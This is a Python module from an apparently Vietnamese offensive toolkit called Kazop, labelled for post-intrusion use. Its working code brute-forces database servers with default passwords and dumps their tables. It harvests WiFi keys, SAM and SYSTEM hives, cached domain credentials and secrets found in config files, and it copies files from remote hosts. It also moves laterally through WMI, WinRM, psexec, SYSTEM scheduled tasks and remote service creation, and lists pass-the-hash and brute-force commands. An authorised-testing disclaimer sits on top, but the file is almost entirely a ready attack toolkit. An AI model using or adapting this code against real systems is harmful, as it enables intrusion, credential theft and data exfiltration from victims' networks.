"""
Kazop - Module 9: Post-Intrusion Tools
Các lệnh can thiệp SAU KHI đã xâm nhập được: SQL dump, file extract,
credential harvest, remote command, network pivot.

⚠ CHỈ sử dụng trên hệ thống BẠN ĐƯỢC PHÉP kiểm tra!
"""
import os
import re
import time
from datetime import datetime
from core.banner import status, header, subheader, confirm, _c
from core.config import config
from core.utils import timestamp, run_ps, run_cmd, save_report
from core.installer import ensure_tool


# ═══════════════════════════════════════════════════════════
# F44 — SQL DATABASE DUMP (sqlmap / manual)
# ═══════════════════════════════════════════════════════════
def f44_sql_dump(scanner):
    """Dump SQL databases found on the network. Uses sqlmap if available."""
    header("F44 — SQL Database Discovery & Dump")

    from colorama import Fore, Style

    machines = config.get("_mass_machines", [])

    # Find SQL servers
    sql_ports = {1433: "MSSQL", 3306: "MySQL", 5432: "PostgreSQL", 27017: "MongoDB"}

    # Scan for SQL ports if not already scanned
    target = config.get("target_range") or config.get("target")
    if not target:
        status("No target set!", "error")
        return

    subheader("Scanning for database servers...")

    if machines:
        db_targets = []
        for m in machines:
            for p in m.open_ports:
                if p["port"] in sql_ports:
                    db_targets.append((m.ip, p["port"], sql_ports[p["port"]]))
    else:
        # Quick scan for DB ports
        db_targets = []
        for port, name in sql_ports.items():
            hosts, _ = scanner._run_xml([
                "-sS", "-sV", "-p", str(port), "--open",
                config["nmap_timing"], target
            ], timeout=60)
            for h in hosts:
                for p in h.get("ports", []):
                    if p.get("state") == "open":
                        db_targets.append((h["ip"], port, name))

    if not db_targets:
        status("No database servers found.", "info")
        return

    # List found databases
    print(f"\n  {Fore.YELLOW}═══ DATABASE SERVERS FOUND ═══{Style.RESET_ALL}")
    for i, (ip, port, dbtype) in enumerate(db_targets, 1):
        print(f"  [{i}] {ip}:{port} — {dbtype}")

    choice = input(f"\n  Select target (1-{len(db_targets)}, or 'all'): ").strip()

    if choice.lower() == "all":
        targets = db_targets
    elif choice.isdigit() and 1 <= int(choice) <= len(db_targets):
        targets = [db_targets[int(choice) - 1]]
    else:
        return

    for ip, port, dbtype in targets:
        _dump_database(ip, port, dbtype)


def _dump_database(ip, port, dbtype):
    """Dump a specific database."""
    from colorama import Fore, Style

    subheader(f"Dumping {dbtype} @ {ip}:{port}")

    if dbtype == "MSSQL":
        _dump_mssql(ip, port)
    elif dbtype == "MySQL":
        _dump_mysql(ip, port)
    elif dbtype == "PostgreSQL":
        _dump_postgres(ip, port)
    elif dbtype == "MongoDB":
        _dump_mongodb(ip, port)


def _dump_mssql(ip, port):
    """Dump Microsoft SQL Server."""

    # Try default/weak credentials
    creds = [
        ("sa", ""),
        ("sa", "sa"),
        ("sa", "123456"),
        ("sa", "password"),
        ("sa", "P@ssw0rd"),
        ("admin", "admin"),
    ]

    # Method 1: PowerShell + SqlClient
    for user, passwd in creds:
        status(f"  Trying {user}:{passwd}...", "run")

        conn_str = (
            f"Server={ip},{port};Database=master;User Id={user};"
            f"Password={passwd};TrustServerCertificate=True;Connection Timeout=5"
        )

        cmd = f"""
try {{
    $conn = New-Object System.Data.SqlClient.SqlConnection("{conn_str}")
    $conn.Open()
    $cmd = $conn.CreateCommand()
    $cmd.CommandText = "SELECT name FROM sys.databases"
    $reader = $cmd.ExecuteReader()
    while ($reader.Read()) {{ $reader["name"] }}
    $conn.Close()
    "SUCCESS"
}} catch {{ "FAIL: $_" }}
"""
        stdout, _, rc = run_ps(cmd)

        if stdout and "SUCCESS" in stdout:
            status(f"  MSSQL login success: {user}:{passwd}", "critical")

            # List databases
            dbs = [l.strip() for l in stdout.split("\n")
                   if l.strip() and l.strip() not in ("SUCCESS", "FAIL")]

            status(f"  Databases: {', '.join(dbs)}", "info")

            # Dump each database
            for db in dbs:
                if db in ("master", "tempdb", "model", "msdb"):
                    continue

                status(f"  Dumping tables from [{db}]...", "run")

                table_cmd = f"""
$conn = New-Object System.Data.SqlClient.SqlConnection("{conn_str.replace('Database=master', f'Database={db}')}")
$conn.Open()
$cmd = $conn.CreateCommand()
$cmd.CommandText = "SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE='BASE TABLE'"
$reader = $cmd.ExecuteReader()
while ($reader.Read()) {{ $reader["TABLE_NAME"] }}
$conn.Close()
"""
                stdout2, _, _ = run_ps(table_cmd)
                if stdout2:
                    tables = [t.strip() for t in stdout2.split("\n") if t.strip()]
                    status(f"  Tables in [{db}]: {', '.join(tables[:10])}", "info")

                    # Dump interesting tables (users, accounts, etc.)
                    interesting = ["user", "account", "login", "admin", "password",
                                 "credential", "config", "setting", "member", "customer"]

                    for table in tables:
                        if any(kw in table.lower() for kw in interesting):
                            status(f"  Dumping [{db}].[{table}]...", "critical")

                            dump_cmd = f"""
$conn = New-Object System.Data.SqlClient.SqlConnection("{conn_str.replace('Database=master', f'Database={db}')}")
$conn.Open()
$cmd = $conn.CreateCommand()
$cmd.CommandText = "SELECT TOP 100 * FROM [{table}]"
$adapter = New-Object System.Data.SqlClient.SqlDataAdapter($cmd)
$dt = New-Object System.Data.DataTable
$adapter.Fill($dt) | Out-Null
$conn.Close()
$dt | ConvertTo-Csv -NoTypeInformation | Out-String
"""
                            stdout3, _, _ = run_ps(dump_cmd)
                            if stdout3:
                                report_path = save_report(
                                    f"sqldump_{db}_{table}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv",
                                    stdout3
                                )
                                status(f"  Saved: {report_path}", "ok")
            return

    status("  No valid MSSQL credentials found.", "info")

    # Method 2: Try sqlmap if URL is available
    _try_sqlmap_guide(ip, port, "MSSQL")


def _dump_mysql(ip, port):
    """Dump MySQL database."""

    creds = [("root", ""), ("root", "root"), ("root", "123456"),
             ("admin", "admin"), ("mysql", "mysql")]

    # Check if mysql client is available
    stdout, _, rc = run_cmd("mysql --version", timeout=5, shell=True)
    has_mysql = rc == 0

    if has_mysql:
        for user, passwd in creds:
            status(f"  Trying {user}:{passwd}...", "run")

            pwd_flag = f'-p"{passwd}"' if passwd else "--skip-password"
            cmd = f'mysql -h {ip} -P {port} -u {user} {pwd_flag} -e "SHOW DATABASES;" --connect-timeout=5 2>&1'

            stdout, _, rc = run_cmd(cmd, timeout=15, shell=True)
            if rc == 0 and stdout and "Database" in stdout:
                status(f"  MySQL login: {user}:{passwd}", "critical")

                dbs = [l.strip() for l in stdout.split("\n")
                       if l.strip() and l.strip() not in ("Database", "information_schema",
                                                           "mysql", "performance_schema", "sys")]

                for db in dbs:
                    dump_cmd = f'mysqldump -h {ip} -P {port} -u {user} {pwd_flag} {db} 2>&1'
                    stdout2, _, _ = run_cmd(dump_cmd, timeout=60, shell=True)
                    if stdout2:
                        rpath = save_report(
                            f"mysqldump_{db}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.sql",
                            stdout2
                        )
                        status(f"  Dumped: {rpath}", "ok")
                return

    status("  MySQL client not found or no valid creds.", "info")
    _try_sqlmap_guide(ip, port, "MySQL")


def _dump_postgres(ip, port):
    """Dump PostgreSQL database."""
    creds = [("postgres", ""), ("postgres", "postgres"), ("postgres", "123456")]

    stdout, _, rc = run_cmd("psql --version", timeout=5, shell=True)
    has_psql = rc == 0

    if has_psql:
        for user, passwd in creds:
            os.environ["PGPASSWORD"] = passwd
            cmd = f'psql -h {ip} -p {port} -U {user} -l -t --no-password 2>&1'
            stdout, _, rc = run_cmd(cmd, timeout=10, shell=True)
            if rc == 0 and stdout:
                status(f"  PostgreSQL login: {user}:{passwd}", "critical")

                dbs = [l.split("|")[0].strip() for l in stdout.split("\n")
                       if "|" in l and l.split("|")[0].strip()
                       and l.split("|")[0].strip() not in ("template0", "template1", "postgres")]

                for db in dbs:
                    dump_cmd = f'pg_dump -h {ip} -p {port} -U {user} {db} 2>&1'
                    stdout2, _, _ = run_cmd(dump_cmd, timeout=60, shell=True)
                    if stdout2:
                        rpath = save_report(
                            f"pgdump_{db}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.sql",
                            stdout2
                        )
                        status(f"  Dumped: {rpath}", "ok")
                return

    _try_sqlmap_guide(ip, port, "PostgreSQL")


def _dump_mongodb(ip, port):
    """Dump MongoDB."""
    stdout, _, rc = run_cmd("mongodump --version", timeout=5, shell=True)

    if rc == 0:
        dump_dir = os.path.join("reports", f"mongodump_{datetime.now().strftime('%Y%m%d_%H%M%S')}")
        cmd = f'mongodump --host {ip} --port {port} --out "{dump_dir}" 2>&1'
        stdout, _, rc = run_cmd(cmd, timeout=120, shell=True)
        if rc == 0:
            status(f"  MongoDB dumped to: {dump_dir}", "ok")
        else:
            status("  MongoDB dump failed — may need auth.", "warn")
    else:
        status("  mongodump not found. Install: choco install mongodb-tools", "info")


def _try_sqlmap_guide(ip, port, dbtype):
    """Check sqlmap availability and provide guidance."""
    from colorama import Fore, Style

    stdout, _, rc = run_cmd("sqlmap --version", timeout=5, shell=True)
    has_sqlmap = rc == 0

    # Check if python sqlmap is available
    if not has_sqlmap:
        stdout, _, rc = run_cmd("python -m sqlmap --version 2>&1", timeout=5, shell=True)
        if rc == 0:
            has_sqlmap = True

    if has_sqlmap:
        status("sqlmap is available!", "ok")
        print(f"""
  {Fore.YELLOW}SQLMap commands for {dbtype} @ {ip}:{port}:{Style.RESET_ALL}

  # Test for SQL injection on a URL:
  sqlmap -u "http://{ip}:{port}/page?id=1" --dbs

  # Dump all databases:
  sqlmap -u "http://{ip}:{port}/page?id=1" --dump-all

  # Direct connection (if creds found):
  sqlmap -d "{dbtype.lower()}://user:pass@{ip}:{port}/dbname" --dump
""")
    else:
        status("sqlmap not found.", "info")
        print(f"""
  {Fore.YELLOW}Install sqlmap:{Style.RESET_ALL}
  pip install sqlmap
  # or: git clone https://github.com/sqlmapproject/sqlmap.git
""")

    # Try direct connection with sqlmap
    url = input(f"  Enter URL to test (or ENTER to skip): ").strip()
    if url:
        sqlmap_cmd = f'sqlmap -u "{url}" --batch --dbs --random-agent'
        if confirm(f"Run: {sqlmap_cmd}?"):
            ensure_tool("sqlmap", "pip install sqlmap")
            stdout, _, _ = run_cmd(sqlmap_cmd, timeout=300, shell=True)
            if stdout:
                rpath = save_report(
                    f"sqlmap_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt",
                    stdout
                )
                status(f"sqlmap output: {rpath}", "ok")


# ═══════════════════════════════════════════════════════════
# F45 — CREDENTIAL HARVESTING
# ═══════════════════════════════════════════════════════════
def f45_credential_harvest(scanner):
    """Extract credentials from compromised machines."""
    header("F45 — Credential Harvesting")

    from colorama import Fore, Style

    creds_found = []

    # 1. WiFi passwords
    subheader("WiFi Stored Passwords")
    stdout, _, _ = run_ps(
        '(netsh wlan show profiles) | Select-String "\\s+:\\s" | '
        'ForEach-Object { $_.ToString().Split(":")[1].Trim() } | '
        'ForEach-Object { $p = $_; '
        '$k = (netsh wlan show profile name="$p" key=clear) | '
        'Select-String "Key Content"; '
        'if ($k) { "$p : $($k.ToString().Split(":")[1].Trim())" } '
        'else { "$p : [no key]" } }'
    )
    if stdout:
        for line in stdout.strip().split("\n"):
            if line.strip() and "[no key]" not in line:
                creds_found.append(("WiFi", line.strip()))
                status(f"  WiFi: {line.strip()}", "critical")

    # 2. Browser saved passwords (Chrome - SQLite)
    subheader("Chrome Saved Credentials")
    chrome_db = os.path.expandvars(
        r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data"
    )
    if os.path.isfile(chrome_db):
        status("Chrome Login Data found — encrypted with DPAPI", "warn")
        status("Use Mimikatz or SharpChrome for decryption", "info")
        creds_found.append(("Chrome", f"Login DB: {chrome_db}"))

    # 3. VNC passwords (already covered but let's be thorough)
    subheader("VNC Configuration Files")
    vnc_locations = [
        r"C:\Program Files (x86)\FNetClient\UltraVNC.ini",
        r"C:\Program Files\UltraVNC\ultravnc.ini",
        r"C:\Program Files (x86)\UltraVNC\ultravnc.ini",
    ]
    for loc in vnc_locations:
        if os.path.isfile(loc):
            from core.utils import parse_vnc_ini
            result = parse_vnc_ini(loc)
            if result.get("password_decrypted"):
                creds_found.append(("VNC", f"{result['password_decrypted']} (from {loc})"))
                status(f"  VNC: {result['password_decrypted']}", "critical")

    # 4. Windows Credential Manager
    subheader("Windows Credential Manager")
    stdout, _, _ = run_ps("cmdkey /list")
    if stdout and "Target:" in stdout:
        targets = re.findall(r"Target:\s+(.+)", stdout)
        for t in targets:
            creds_found.append(("CredMgr", t.strip()))
            status(f"  Stored: {t.strip()}", "info")

    # 5. SAM hashes (need admin)
    subheader("SAM Hashes")
    stdout, _, rc = run_ps(
        'try { reg save HKLM\\SAM reports\\sam.hive /y 2>&1; "OK" } catch { "FAIL" }'
    )
    if "OK" in (stdout or ""):
        status("SAM hive exported to reports\\sam.hive", "critical")
        creds_found.append(("SAM", "reports\\sam.hive"))
        # Also get SYSTEM hive
        run_ps('reg save HKLM\\SYSTEM reports\\system.hive /y')
        status("SYSTEM hive exported — use secretsdump.py to extract", "info")

    # 6. Cached credentials
    subheader("Cached Domain Credentials")
    stdout, _, _ = run_ps(
        'Get-ItemProperty "HKLM:\\SECURITY\\Cache" -ErrorAction SilentlyContinue | '
        'Select-Object *'
    )
    if stdout and "NL$" in stdout:
        status("Cached domain credentials found!", "warn")
        creds_found.append(("DomainCache", "HKLM\\SECURITY\\Cache"))

    # 7. Network config files with passwords
    subheader("Config Files with Potential Passwords")
    config_patterns = [
        (r"B:\Bclient\NBMSClient\data", "*.ini"),
        (r"C:\Program Files (x86)\FNetClient", "*.ini"),
        (r"G:\GCP Menu", "*.json"),
    ]

    for base_dir, pattern in config_patterns:
        if os.path.isdir(base_dir):
            for root, dirs, files in os.walk(base_dir):
                for f in files:
                    if f.lower().endswith(pattern.replace("*", "")):
                        full = os.path.join(root, f)
                        try:
                            with open(full, "r", errors="replace") as fh:
                                content = fh.read(4096)
                            # Look for password-like strings
                            pwd_matches = re.findall(
                                r'(?i)(pass(?:word)?|pwd|key|secret|token)\s*[=:]\s*(.+)',
                                content
                            )
                            for key, val in pwd_matches:
                                val = val.strip()[:50]
                                if val and val not in ('""', "''", "0", "null", "none"):
                                    creds_found.append(("Config", f"{key}={val} ({full})"))
                                    status(f"  {key}={val} in {f}", "critical")
                        except Exception:
                            pass

    # Summary
    print(f"\n  {Fore.YELLOW}═══ CREDENTIAL HARVEST SUMMARY ═══{Style.RESET_ALL}")
    print(f"  {'#':<4} {'Type':<12} {'Credential'}")
    print(f"  {'─'*4} {'─'*12} {'─'*50}")
    for i, (ctype, cred) in enumerate(creds_found, 1):
        print(f"  {i:<4} {ctype:<12} {cred[:60]}")

    status(f"Total credentials found: {len(creds_found)}", "critical")

    # Save
    if creds_found:
        report = "# Credential Harvest Report\n\n"
        report += f"Date: {timestamp()}\n\n"
        for ctype, cred in creds_found:
            report += f"- [{ctype}] {cred}\n"
        save_report(f"creds_{datetime.now().strftime('%Y%m%d_%H%M%S')}.md", report)

    return creds_found


# ═══════════════════════════════════════════════════════════
# F46 — NETWORK TOOL INTEGRATION HUB
# ═══════════════════════════════════════════════════════════
def f46_tool_hub(scanner):
    """Launch integrated network tools: Responder, CrackMapExec, etc."""
    header("F46 — Network Tool Hub")

    from colorama import Fore, Style

    tools = {
        "1": ("Responder", "responder", "pip install Responder",
              "LLMNR/NBT-NS/mDNS Poisoner — capture NTLMv2 hashes"),
        "2": ("NetExec/CrackMapExec", "nxc", "pip install netexec",
              "Network execution — spray creds, exec commands, dump SAM"),
        "3": ("Impacket", "impacket-secretsdump", "pip install impacket",
              "secretsdump, psexec, wmiexec, smbclient"),
        "4": ("sqlmap", "sqlmap", "pip install sqlmap",
              "SQL injection testing & database dump"),
        "5": ("Hydra", "hydra", "choco install thc-hydra",
              "Password brute force — VNC, RDP, SMB, SSH, HTTP"),
        "6": ("Gobuster", "gobuster", "choco install gobuster",
              "Directory/file brute force on web servers"),
        "7": ("Nikto", "nikto", "choco install nikto",
              "Web server vulnerability scanner"),
    }

    # Check availability
    print(f"\n  {Fore.YELLOW}═══ TOOL AVAILABILITY ═══{Style.RESET_ALL}")
    print(f"  {'#':<4} {'Tool':<25} {'Status':<12} {'Description'}")
    print(f"  {'─'*4} {'─'*25} {'─'*12} {'─'*40}")

    for key, (name, check_cmd, install_cmd, desc) in tools.items():
        stdout, _, rc = run_cmd(f"{check_cmd} --version 2>&1", timeout=5, shell=True)
        if rc != 0:
            stdout, _, rc = run_cmd(f"python -m {check_cmd} --version 2>&1", timeout=5, shell=True)

        available = rc == 0
        stat = f"{Fore.GREEN}Available{Style.RESET_ALL}" if available else f"{Fore.RED}Missing{Style.RESET_ALL}"
        print(f"  [{key}] {name:<25} {stat:<21} {desc[:40]}")

    print(f"\n  {Fore.CYAN}[I]{Style.RESET_ALL} Install missing tools")
    print(f"  {Fore.CYAN}[R]{Style.RESET_ALL} Run a tool with custom command")

    choice = input(f"\n  {Fore.GREEN}kazop{Style.RESET_ALL}:{Fore.CYAN}tools{Style.RESET_ALL}> ").strip()

    if choice.upper() == "I":
        # Install all missing
        for key, (name, check_cmd, install_cmd, desc) in tools.items():
            stdout, _, rc = run_cmd(f"{check_cmd} --version 2>&1", timeout=5, shell=True)
            if rc != 0:
                status(f"Installing {name}...", "run")
                stdout, _, rc = run_cmd(install_cmd, timeout=120, shell=True)
                if rc == 0:
                    status(f"  {name} installed!", "ok")
                else:
                    status(f"  {name} install failed", "error")

    elif choice.upper() == "R":
        cmd = input("  Command: ").strip()
        if cmd:
            status(f"Running: {cmd}", "run")
            stdout, stderr, rc = run_cmd(cmd, timeout=600, shell=True)
            if stdout:
                print(f"  {stdout[:3000]}")
            if stderr:
                print(f"  {Fore.RED}{stderr[:500]}{Style.RESET_ALL}")

    elif choice in tools:
        name, check_cmd, install_cmd, desc = tools[choice]
        _launch_tool_interactive(name, check_cmd, install_cmd)


def _launch_tool_interactive(name, check_cmd, install_cmd):
    """Launch a tool interactively."""
    from colorama import Fore, Style

    target = config.get("target", "")

    templates = {
        "Responder": [
            f"responder -I eth0 -rdw",
            f"responder -I Ethernet -rdw",
        ],
        "NetExec/CrackMapExec": [
            f"nxc smb {target} --shares",
            f"nxc smb {target} -u '' -p '' --shares",
            f"nxc smb {target} -u admin -p 'P@ssw0rd' --sam",
            f"nxc smb {target}/24 --gen-relay-list relay.txt",
        ],
        "Impacket": [
            f"impacket-secretsdump -sam sam.hive -system system.hive LOCAL",
            f"impacket-psexec admin:password@{target}",
            f"impacket-wmiexec admin:password@{target}",
            f"impacket-smbclient admin:password@{target}",
            f"impacket-ntlmrelayx -tf targets.txt -smb2support",
        ],
        "sqlmap": [
            f'sqlmap -u "http://{target}/page?id=1" --dbs --batch',
            f'sqlmap -u "http://{target}/page?id=1" --dump-all --batch',
            f'sqlmap -d "mssql://sa:password@{target}:1433/master" --dump',
        ],
        "Hydra": [
            f"hydra -l admin -P passwords.txt {target} vnc",
            f"hydra -l admin -P passwords.txt {target} rdp",
            f"hydra -l admin -P passwords.txt {target} smb",
            f"hydra -l admin -P passwords.txt {target} ssh",
        ],
    }

    cmds = templates.get(name, [])

    if cmds:
        print(f"\n  {Fore.YELLOW}Template commands for {name}:{Style.RESET_ALL}")
        for i, cmd in enumerate(cmds, 1):
            print(f"  [{i}] {cmd}")

    print(f"\n  Enter a number, or type a custom command:")
    cmd = input(f"  {Fore.GREEN}{name}{Style.RESET_ALL}> ").strip()

    if cmd.isdigit() and 1 <= int(cmd) <= len(cmds):
        cmd = cmds[int(cmd) - 1]

    if cmd:
        # Ensure tool is installed
        ensure_tool(check_cmd, install_cmd)

        status(f"Running: {cmd}", "run")
        stdout, stderr, rc = run_cmd(cmd, timeout=600, shell=True)
        if stdout:
            print(f"\n{stdout[:5000]}")
            # Save output
            rpath = save_report(
                f"{name.lower().replace('/', '_')}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt",
                stdout
            )
            status(f"Output saved: {rpath}", "ok")


# ═══════════════════════════════════════════════════════════
# F47 — FILE EXTRACT / LOOT
# ═══════════════════════════════════════════════════════════
def f47_file_extract(scanner):
    """Extract interesting files from compromised machines."""
    header("F47 — File Extraction")

    from colorama import Fore, Style

    target = input(f"  Target IP (ENTER for local): ").strip()

    interesting_patterns = [
        ("Passwords/Config", [
            r"*password*", r"*passwd*", r"*credentials*",
            r"*.ini", r"*config*", r"*secret*",
        ]),
        ("Database", [
            r"*.sql", r"*.db", r"*.sqlite", r"*.mdb",
        ]),
        ("Documents", [
            r"*.xlsx", r"*.docx", r"*.csv",
        ]),
    ]

    print(f"\n  {Fore.YELLOW}What to extract:{Style.RESET_ALL}")
    print(f"  [1] Password/config files")
    print(f"  [2] Database files")
    print(f"  [3] Documents (xlsx, docx, csv)")
    print(f"  [4] All of the above")
    print(f"  [5] Custom search pattern")

    choice = input("  > ").strip()

    search_dir = input("  Search directory (default: C:\\): ").strip() or "C:\\"

    patterns = []
    if choice == "1":
        patterns = interesting_patterns[0][1]
    elif choice == "2":
        patterns = interesting_patterns[1][1]
    elif choice == "3":
        patterns = interesting_patterns[2][1]
    elif choice == "4":
        for _, pats in interesting_patterns:
            patterns.extend(pats)
    elif choice == "5":
        custom = input("  Pattern (e.g. *.txt): ").strip()
        patterns = [custom]

    if not patterns:
        return

    found_files = []

    for pattern in patterns:
        if target:
            # Remote search
            cmd = (
                f'Invoke-Command -ComputerName {target} -ScriptBlock {{\n'
                f'  Get-ChildItem -Path "{search_dir}" -Recurse -Filter "{pattern}" '
                f'-ErrorAction SilentlyContinue | '
                f'Select-Object FullName, Length, LastWriteTime | '
                f'Format-Table -AutoSize | Out-String\n'
                f'}}'
            )
        else:
            cmd = (
                f'Get-ChildItem -Path "{search_dir}" -Recurse -Filter "{pattern}" '
                f'-ErrorAction SilentlyContinue -Depth 5 | '
                f'Select-Object FullName, Length, LastWriteTime | '
                f'Format-Table -AutoSize | Out-String'
            )

        stdout, _, _ = run_ps(cmd)
        if stdout:
            for line in stdout.strip().split("\n"):
                if line.strip() and not line.startswith("-") and "FullName" not in line:
                    found_files.append(line.strip())

    if found_files:
        print(f"\n  {Fore.YELLOW}═══ FILES FOUND ═══{Style.RESET_ALL}")
        for i, f in enumerate(found_files[:50], 1):
            print(f"  {i:3}. {f[:80]}")

        status(f"Total files: {len(found_files)}", "info")

        # Option to copy
        if confirm("Copy files to reports folder?"):
            for f_line in found_files[:20]:
                parts = f_line.split()
                if parts:
                    src = parts[0]
                    fname = os.path.basename(src)
                    dest = os.path.join("reports", f"loot_{fname}")

                    if target:
                        cmd = f'Copy-Item -Path "\\\\{target}\\{src.replace(":", "$")}" -Destination "{dest}" -ErrorAction SilentlyContinue'
                    else:
                        cmd = f'Copy-Item -Path "{src}" -Destination "{dest}" -ErrorAction SilentlyContinue'

                    run_ps(cmd)

            status("Files copied to reports/", "ok")
    else:
        status("No matching files found.", "info")


# ═══════════════════════════════════════════════════════════
# F48 — NETWORK PIVOT & LATERAL MOVEMENT
# ═══════════════════════════════════════════════════════════
def f48_lateral_movement(scanner):
    """Test lateral movement capabilities across the network."""
    header("F48 — Lateral Movement Testing")

    from colorama import Fore, Style

    machines = config.get("_mass_machines", [])

    target = config.get("target", "")

    print(f"""
  {Fore.YELLOW}═══ LATERAL MOVEMENT TECHNIQUES ═══{Style.RESET_ALL}

  {Fore.CYAN}[1]{Style.RESET_ALL} Pass-the-Hash (PTH) — relay NTLM hashes
  {Fore.CYAN}[2]{Style.RESET_ALL} WMI Exec — remote command via WMI
  {Fore.CYAN}[3]{Style.RESET_ALL} PSExec — remote exec via SMB
  {Fore.CYAN}[4]{Style.RESET_ALL} WinRM — remote PowerShell
  {Fore.CYAN}[5]{Style.RESET_ALL} SMB File Drop — copy payload via SMB
  {Fore.CYAN}[6]{Style.RESET_ALL} Scheduled Task — create remote task
  {Fore.CYAN}[7]{Style.RESET_ALL} Service Create — install remote service
""")

    choice = input(f"  {Fore.GREEN}kazop{Style.RESET_ALL}:{Fore.CYAN}lateral{Style.RESET_ALL}> ").strip()
    target_ip = input("  Target IP: ").strip() or target

    if choice == "1":
        # PTH guidance
        print(f"""
  {Fore.YELLOW}Pass-the-Hash:{Style.RESET_ALL}
  1. Extract hashes: impacket-secretsdump -sam sam.hive -system system.hive LOCAL
  2. Use hash:       impacket-psexec -hashes :NTLMHASH admin@{target_ip}
  3. Or NetExec:     nxc smb {target_ip} -u admin -H NTLMHASH --exec-method smbexec -x "whoami"
""")

    elif choice == "2":
        cmd = input("  Command to execute: ").strip() or "hostname"
        ps_cmd = (
            f'Invoke-WmiMethod -ComputerName {target_ip} -Class Win32_Process '
            f'-Name Create -ArgumentList "cmd.exe /c {cmd} > C:\\temp_output.txt"'
        )
        if confirm(f"WMI exec on {target_ip}?"):
            stdout, _, rc = run_ps(ps_cmd)
            if rc == 0:
                time.sleep(2)
                # Read output
                stdout2, _, _ = run_ps(
                    f'type \\\\{target_ip}\\c$\\temp_output.txt 2>&1'
                )
                if stdout2:
                    print(f"  Output: {stdout2.strip()}")
                # Cleanup
                run_ps(f'Remove-Item \\\\{target_ip}\\c$\\temp_output.txt -Force -ErrorAction SilentlyContinue')
                status("WMI exec successful!", "ok")
            else:
                status("WMI exec failed!", "error")

    elif choice == "3":
        # PSExec via Impacket
        user = input("  Username: ").strip() or "admin"
        passwd = input("  Password: ").strip()
        cmd = f'impacket-psexec {user}:{passwd}@{target_ip}'
        print(f"\n  Run: {cmd}")
        if confirm("Execute?"):
            ensure_tool("impacket-psexec", "pip install impacket")
            stdout, _, _ = run_cmd(cmd, timeout=30, shell=True)
            if stdout:
                print(stdout[:2000])

    elif choice == "4":
        cmd = input("  PowerShell command: ").strip() or "hostname; whoami"
        ps_cmd = f'Invoke-Command -ComputerName {target_ip} -ScriptBlock {{ {cmd} }}'
        if confirm(f"WinRM to {target_ip}?"):
            stdout, _, rc = run_ps(ps_cmd)
            if stdout:
                print(f"  {stdout.strip()}")

    elif choice == "5":
        src = input("  Local file to copy: ").strip()
        dst = input(f"  Remote path (default: C$\\temp): ").strip() or "C$\\temp"
        if src:
            full_dst = f"\\\\{target_ip}\\{dst}"
            cmd = f'copy "{src}" "{full_dst}"'
            if confirm(f"Copy to {full_dst}?"):
                stdout, _, rc = run_cmd(cmd, timeout=30, shell=True)
                status("Copied!" if rc == 0 else "Failed!", "ok" if rc == 0 else "error")

    elif choice == "6":
        script = input("  Script/command: ").strip()
        name = input("  Task name: ").strip() or "KazopTask"
        cmd = (
            f'schtasks /create /s {target_ip} /tn "{name}" '
            f'/tr "{script}" /sc onstart /ru SYSTEM /f'
        )
        if confirm(f"Create task on {target_ip}?"):
            stdout, _, rc = run_cmd(cmd, timeout=15, shell=True)
            status("Task created!" if rc == 0 else "Failed!", "ok" if rc == 0 else "error")

    elif choice == "7":
        exe = input("  Service executable: ").strip()
        name = input("  Service name: ").strip() or "KazopSvc"
        cmd = f'sc \\\\{target_ip} create {name} binPath= "{exe}" start= auto'
        if confirm(f"Create service on {target_ip}?"):
            stdout, _, rc = run_cmd(cmd, timeout=15, shell=True)
            if rc == 0:
                run_cmd(f'sc \\\\{target_ip} start {name}', timeout=15, shell=True)
                status("Service created and started!", "ok")


def run_all(scanner):
    """Run all post-intrusion flows."""
    f44_sql_dump(scanner)
    f45_credential_harvest(scanner)
    f47_file_extract(scanner)
